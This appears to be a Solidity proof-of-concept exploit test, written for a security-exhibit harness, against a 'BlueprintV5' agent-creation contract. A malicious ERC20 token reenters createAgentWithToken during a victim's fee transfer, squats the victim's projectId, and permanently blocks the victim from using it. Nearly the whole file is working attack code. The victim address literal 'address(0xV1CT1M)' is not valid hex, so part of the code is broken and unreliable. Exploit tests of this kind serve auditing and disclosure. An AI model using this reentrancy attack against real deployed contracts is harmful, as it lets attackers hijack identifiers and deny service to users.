// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract EvilToken_9120_L11_r1 {
    BlueprintV5 public bp;
    bytes32 public targetProjectId;
    bool public struck;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function setParams(address bp_, bytes32 pid) external {
        bp = BlueprintV5(bp_);
        targetProjectId = pid;
    }

    function mint(address to, uint256 a) external {
        balanceOf[to] += a;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    // Called by Blueprint (payWithERC20) during victim's fee payment.
    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        if (!struck && msg.sender == address(bp)) {
            struck = true;
            // Reenter before outer call registers the projectId: squat it for this contract.
            bp.createAgentWithToken(targetProjectId, "evil", address(0), "http://evil", address(this));
        }
        allowance[f][msg.sender] -= a;
        balanceOf[f] -= a;
        balanceOf[t] += a;
        return true;
    }

    function totalSupply() external view returns (uint256) {
        return 0;
    }
}

contract Exploit_9120_L11_r1 is ExhibitHarness {
    EvilToken_9120_L11_r1 evil;
    address victim = address(0xV1CT1M);

    function _setupProtocol() internal {
        evil = new EvilToken_9120_L11_r1();
        evil.mint(address(this), 1_000_000e18);
        // admin whitelists the hook token as a payment address (owner-gated)
        blueprint.addPaymentAddress(address(evil));
        blueprint.setCreateAgentTokenCost(address(evil), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(evil), 100e18);
        // token approves blueprint for its own inner payment
        evil.approve(address(blueprint), type(uint256).max);
    }

    function _setupVictim() internal {
        evil.mint(victim, 10_000e18);
        vm.prank(victim);
        evil.approve(address(blueprint), type(uint256).max);
    }

    function _createAgentCall(address user, bytes32 pid, string memory cfg)
        internal
        returns (bool ok)
    {
        vm.prank(user);
        (ok,) = address(blueprint).call(
            abi.encodeCall(
                BlueprintCore.createAgentWithToken, (pid, cfg, address(0), "http://app.crestal.network", address(evil))
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must whitelist the hook token

        _setupProtocol();
        _setupVictim();

        _attacker(address(evil));
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));

        evil.setParams(address(blueprint), pidB);

        // probe BEFORE: a fresh legitimate agent creation must succeed
        vm.prank(victim);
        bool okBefore = _probe(
            "createAgent",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createAgentWithToken,
                (pidA, "cfg-before", address(0), "http://app.crestal.network", address(evil))
            )
        );
        assertTrue(okBefore, "probe-before failed");

        // ATTACK: victim tries to create agent under pidB; during the fee transfer
        // the EvilToken reenters and registers pidB for itself, then the outer call reverts.
        bool attackOk = _createAgentCall(victim, pidB, "cfg-attack");
        assertFalse(attackOk, "outer create should have reverted after reentrant squat");
        assertTrue(evil.struck(), "reentrant callback did not fire");

        // pidB now exists (stolen by the attacker token) even though victim's tx reverted
        (bool infoOk,) = address(blueprint).call(
            abi.encodeCall(BlueprintCore.getProjectInfo, (pidB))
        );
        assertTrue(infoOk, "projectId was not squatted by attacker");

        // probe AFTER: a fresh legitimate creation attempt for pidB must now be bricked
        vm.prank(victim);
        bool okAfter = _probe(
            "createAgent",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createAgentWithToken,
                (pidB, "cfg-after", address(0), "http://app.crestal.network", address(evil))
            )
        );
        assertFalse(okAfter, "victim could still create agent on squatted projectId");

        // victim's own retry also permanently blocked
        bool retryOk = _createAgentCall(victim, pidB, "cfg-retry");
        assertFalse(retryOk, "victim retry unexpectedly succeeded");
    }
}
